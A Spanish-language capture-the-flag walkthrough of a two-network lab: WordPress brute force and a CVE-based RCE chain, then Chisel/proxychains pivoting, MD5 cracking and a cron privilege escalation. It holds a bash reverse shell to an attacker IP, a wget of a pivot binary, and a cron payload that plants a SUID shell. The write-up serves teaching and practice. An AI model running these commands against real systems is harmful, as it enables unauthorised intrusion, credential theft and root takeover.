# NightBlade

Dificultad: Medio

***

### Reconocimiento

El laboratorio despliega dos máquinas conectadas en cascada a través de dos redes internas. Tras ejecutar el script de despliegue, disponemos de dos segmentos:

* `10.10.10.0/24` — red accesible desde la máquina atacante (gateway `10.10.10.1`).
* `20.20.20.0/24` — red interna, sin ruta directa desde el atacante (gateway `20.20.20.1`).

El único host alcanzable inicialmente es `10.10.10.2`, con doble presencia en ambas redes (`10.10.10.2` y `20.20.20.2`). La máquina `20.20.20.3` no responde a `ping` desde el atacante, lo que confirma la necesidad de un pivoting.

Un escaneo completo sobre el objetivo accesible:

```bash
sudo nmap -p- -sS --open --min-rate 1000 -n -Pn 10.10.10.2 -oG allPorts
```

Revela un único puerto abierto:

```
PORT   STATE SERVICE
80/tcp open  http    Apache httpd 2.4.58 (Ubuntu)
```

Encontramos una página con una supuesta terminal, pero después de varias pruebas descartamos cualquier vector de ataque por ahí ya que parece que está muy capada o limitada.

En cambio, el análisis web con `whatweb` y los scripts NSE de nmap identifican una instalación de WordPress bajo `/wp/` con título _"NightBlade Gaming Network"_. El archivo `robots.txt` resulta especialmente interesante:

```
User-agent: *
Disallow: /wp/wp-admin/
Disallow: 4c334d7a5933497a6445417662476c7a644335306548513d0a
```

La segunda entrada es una cadena en hexadecimal. Al decodificarla en dos pasos obtenemos una ruta oculta:

```bash
echo 4c334d7a5933497a6445417662476c7a644335306548513d0a | xxd -r -p
# → L3MzY3IzdEAvbGlzdC50eHQ=
echo 'L3MzY3IzdEAvbGlzdC50eHQ=' | base64 -d
# → /s3cr3t@/list.txt
```

```bash
curl http://10.10.10.2/s3cr3t@/list.txt -o list.txt
```

El archivo contiene 51 contraseñas comunes mezcladas con palabras del tema del laboratorio (`nightblade`, `voidwalker`, `gaming`, `krav0`).

***

### Explotación

#### Enumeración de usuarios y acceso al CMS

La API REST de WordPress expone el usuario administrador:

```bash
curl -s 'http://10.10.10.2/wp/wp-json/wp/v2/users'
# → [{"id":1,"name":"krav0", ...}]
```

`wpscan` confirma la enumeración:

```bash
wpscan --url http://10.10.10.2/wp/ --enumerate u
```

Con el usuario `krav0` y la wordlist extraída, se lanza un ataque de fuerza bruta. Un primer intento forzando `--password-attack xmlrpc` produce un falso negativo por la forma en que WordPress responde a los intentos fallidos por XML-RPC. La clave está en **dejar que WPScan auto-detecte el método**, que en este caso elige `wp-login.php`:

```bash
wpscan --url http://10.10.10.2/wp/ -U krav0 -P list.txt --random-user-agent
# → [SUCCESS] - krav0 / voidwalker
```

#### RCE vía wp2shell

Al entrar vemos la versión de WordPress. 6.9.4 es vulnerable a la cadena de exploits `wp2shell` (CVE-2026-63030 + CVE-2026-60137), que combina una confusión de rutas en el endpoint `/wp-json/batch/v1` con una inyección SQL en `WP_Query` para lograr ejecución remota de comandos sin autenticación. Tras verificar la exposición:

```bash
./wp2shell.py check http://10.10.10.2/wp
# → [*] WordPress version: 6.9.4 VULNERABLE - full RCE chain
# → [+] Batch endpoint reachable (HTTP 207)
# → [+] Route confusion ACTIVE
# → [+] SQL injection CONFIRMED
```

Se obtiene ejecución de comandos como `www-data`:

```bash
./wp2shell.py shell http://10.10.10.2/wp --cmd 'bash -c "bash -i >& /dev/tcp/10.10.10.1/4444 0>&1"'
```

Con un listener `nc -lvnp 4444` en la máquina atacante y estabilización de la TTY con `pty.spawn`.

#### Pivoting: cómo llegar a la red interna

Este es el núcleo del laboratorio. Una vez comprometido el contenedor WordPress, la shell ofrece acceso a **dos interfaces de red**:

```bash
ip a
# 2: eth0@if8: inet 10.10.10.2/24      ← red del atacante
# 9: eth1@if7: inet 20.20.20.2/24      ← red del objetivo final
```

El contenedor es el **puente** entre nuestra máquina (que solo ve `10.10.10.0/24`) y `20.20.20.3` (que solo es visible desde `20.20.20.0/24`). Confirmamos la conectividad desde el contenedor:

```bash
ping -c 2 20.20.20.3        # responde
for p in 22 80; do (echo > /dev/tcp/20.20.20.3/$p) 2>/dev/null && echo "open: $p"; done
# open: 22
# open: 80
```

El problema ahora es poder utilizar **nuestras herramientas** (nmap, ffuf, ssh, curl) contra el objetivo final. Necesitamos montar un túnel que "preste" la conectividad del contenedor a nuestra máquina atacante.

**Chisel: reverse SOCKS5 sobre HTTP**

Se elige **Chisel** por tres razones: es un único binario estático, no requiere root en el contenedor, y permite montar un **SOCKS5 inverso** (`R:socks`), imprescindible porque el contenedor no es alcanzable desde fuera.

El flujo es:

1. **Servidor HTTP en LOCAL** para transferir el binario al contenedor:

```bash
python3 -m http.server 8000
```

2. **Servidor Chisel en LOCAL** con modo reverse:

```bash
./chisel server --reverse --port 9001
```

3. **Cliente Chisel en el contenedor**, que se conecta hacia **LOCAL** y expone el SOCKS5 **en el lado del atacante**:

```bash
cd /tmp
wget http://10.10.10.1:8000/chisel -O chisel
chmod +x chisel
./chisel client 10.10.10.1:9001 R:socks
```

En la salida del servidor Chisel (**LOCAL**) aparece:

```
server: session#1: tun: proxy#R:127.0.0.1:1080=>socks: Listening
```

Es decir, el SOCKS5 queda escuchando en `127.0.0.1:1080` de la máquina atacante. La dirección de la conexión es **inversa** (contenedor → **LOCAL**) porque el contenedor no es directamente accesible, pero una vez establecida, todo el tráfico que el atacante envíe al SOCKS5 saldrá desde el contenedor hacia `20.20.20.0/24`.

**Proxychains: transparencia para las herramientas**

Con el SOCKS5 funcionando, se configura **proxychains** (`/etc/proxychains.conf`):

```
dynamic_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
```

`proxychains` intercepta la función `connect()` de las herramientas mediante `LD_PRELOAD` y redirige todo el tráfico al SOCKS5. Se verifica:

```bash
proxychains4 curl -i http://20.20.20.3/
# → HTTP/1.1 200 OK (Apache2 Ubuntu Default Page)
```

A partir de aquí, la máquina atacante puede operar contra `20.20.20.3` como si estuviera en su red.

**Errores comunes que hay que evitar durante el pivoting**

* **`nmap -sS` no funciona por proxychains**: los raw sockets no pasan por `LD_PRELOAD`. Hay que usar `-sT` (TCP connect), sin `sudo`, con `-Pn` y `--min-rate` moderado.
* **`ffuf`, `gobuster`, `nuclei` son binarios Go**: ignoran proxychains. Deben usar su flag nativo `-x socks5://127.0.0.1:1080` (en ffuf), o `--proxy` en las demás.
* **`ping` no funciona por proxychains**: ICMP no pasa por `connect()`. Solo TCP es interceptado.

Con el túnel operativo, se enumeran los servicios de `20.20.20.3`:

```bash
proxychains4 nmap -sT -Pn -sV -p 22,80 20.20.20.3
proxychains4 curl -i http://20.20.20.3/
```

El puerto 80 sirve la página por defecto de Apache, pero un fuzzing de rutas con `ffuf` (usando su proxy SOCKS5 nativo) revela dos archivos expuestos:

```bash
ffuf -c -w /usr/share/wordlists/dirb/common.txt -x socks5://127.0.0.1:1080 \
  -u "http://20.20.20.3/FUZZ" -t 15 -fc 404
```

```
index.php    [Status: 200, Size: 6592]
db.sql       [Status: 200, Size: 5919]
```

#### Extracción de credenciales

`index.php` es una intranet ficticia de _NightBlade Corp_ con un buscador de empleados y tickets internos. `db.sql` es un volcado de la base de datos con información sensible. Se descarga a través del túnel:

```bash
proxychains4 wget http://20.20.20.3/db.sql
```

El archivo contiene la tabla `employees` con hashes MD5:

```
nightblade → 8621ffdbc5698829397d97767ac13db3
krav0      → bdc814f4789c7678a760a814a7744d1e
jsmith     → 482c811da5d5b4bc6d497ffa98491e38
alice      → 28db548ac69921eca66afe7de34f67f5
bob        → a8af8b1a725629b019f818a55670f0d8
```

También aparece una tabla `sys_auth` que confirma que el usuario `nightblade` tiene `access_level = root`. Se crackea el hash correspondiente:

```bash
echo '8621ffdbc5698829397d97767ac13db3' > hash.txt
hashcat -m 0 -a 0 hash.txt /usr/share/wordlists/seclists/Passwords/Leaked-Databases/rockyou.txt
# → 8621ffdbc5698829397d97767ac13db3:dragon
```

**Credencial válida:** `nightblade : dragon`.

***

### Escalada de privilegios

#### Acceso inicial a `20.20.20.3`

Con las credenciales crackeadas se accede por SSH al servidor, reutilizando el túnel SOCKS5:

```bash
proxychains4 ssh nightblade@20.20.20.3
# password: dragon
```

Ya dentro:

```bash
whoami    # nightblade
id        # uid=1000(nightblade) gid=1000(nightblade)
ip a      # eth0: 20.20.20.3/24 (contenedor Docker en la red pivoting2)
```

La máquina es un contenedor Docker minimizado, sin `sudo`, sin `getcap` útil y con un listado de SUID estándar de Ubuntu. La enumeración del sistema revela un directorio interesante:

```bash
ls -la /opt/scripts/
# -rwxrwxr-x 1 root nightblade 160 check.sh
```

El script pertenece a `root:nightblade` con permisos `rwx` para el **grupo** `nightblade`. Dado que el usuario `nightblade` pertenece a ese grupo, puede **modificar el contenido** del script:

```bash
cat /opt/scripts/check.sh
#!/bin/bash
echo "[$(date)] Checking services..." >> /var/log/check.log
service apache2 status >> /var/log/check.log
service mysql status >> /var/log/check.log
```

Los comandos `service apache2 status` y `service mysql status` requieren privilegios de root. Esto indica que el script se ejecuta periódicamente por **cron como root** (confirmado por el `.bash_history` del usuario, donde hay rastros de intentos anteriores con `pspy64` y de haber añadido `chmod u+s /bin/bash`).

#### Explotación del cron

Se appendea un payload al script para que, en la siguiente ejecución por parte de cron (como root), se cree una copia de `bash` con SUID en `/tmp`:

```bash
echo 'cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash' >> /opt/scripts/check.sh
```

Se espera al siguiente ciclo de cron (aproximadamente un minuto) y se verifica:

```bash
ls -la /tmp/rootbash
# -rwsr-xr-x 1 root root ... /tmp/rootbash
```

El bit **SUID** (`s` en lugar de `x` para el propietario) está activo. Al ejecutarlo con `-p` (privileged mode, para que bash no descarte los privilegios SUID), se obtiene root:

```bash
/tmp/rootbash -p
whoami
# root
id
# uid=0(root) gid=0(root) groups=0(root)
```

***

### Resumen de la cadena

```
robots.txt (hex → base64 → /s3cr3t@/list.txt)
  → wordlist de 51 contraseñas
  → wp-json enumera usuario krav0
  → wpscan (wp-login) → krav0:voidwalker
  → wp2shell (CVE-2026-63030 + CVE-2026-60137) → RCE www-data
  → Chisel (reverse SOCKS5) + proxychains → pivote a 20.20.20.0/24
  → ffuf encuentra /db.sql
  → hashcat rompe nightblade:dragon
  → SSH a 20.20.20.3
  → /opt/scripts/check.sh escribible por grupo + cron root
  → append payload SUID → cron ejecuta
  → /tmp/rootbash -p → ROOT
```
